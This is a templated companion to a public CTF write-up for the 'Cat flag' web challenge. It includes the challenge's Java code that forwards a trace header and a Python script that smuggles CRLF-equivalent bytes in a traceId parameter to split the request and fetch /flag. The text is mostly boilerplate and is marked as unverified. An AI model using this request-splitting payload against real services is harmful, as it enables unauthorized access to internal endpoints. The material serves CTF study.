# Cat flag (web, 60p, 12 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C2D6372E2F5A0910`
> Repository: p4-team/ctf
> Original path: 2019-11-14-dragon-finals/cat_flag/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-11-14-dragon-finals/cat_flag/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 11 14 Dragon Finals
**Difficulty:** 

## Description

Public 2019 11 14 dragon finals write-up for Cat flag (web, 60p, 12 solved).

## Concept

Public 2019 11 14 dragon finals write-up for Cat flag (web, 60p, 12 solved).

## Objective

Reproduce the documented solution for Cat flag (web, 60p, 12 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, strings

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
for (int i = 0; i < names.length; i++) {
    String name = names[i].trim();
    URI url = new URI("http://localhost:8085/cat/" + URLEncoder.encode(name, "UTF-8"));
    HttpGet httpget = new HttpGet(url);
    httpget.setHeader("X-Trace", trace);
    String response = httpclient.execute(httpget, responseHandler);
    cats[i] = response;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import requests

def main():
    host = "http://catflag.hackable.software:8080"
    url = host + "/cats?traceId=1234\xE0\xB4\x8AConnection: keep-alive\xE0\xB4\x8A\xE0\xB4\x8AGET /flag HTTP/1.0\xE0\xB4\x8A\xE0\xB4\x8A"
    r = requests.post(url, json={"names": ["ala", "ola"]})
    print(r.text)

main()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-11-14-dragon-finals/cat_flag/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-11-14-dragon-finals/cat_flag/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
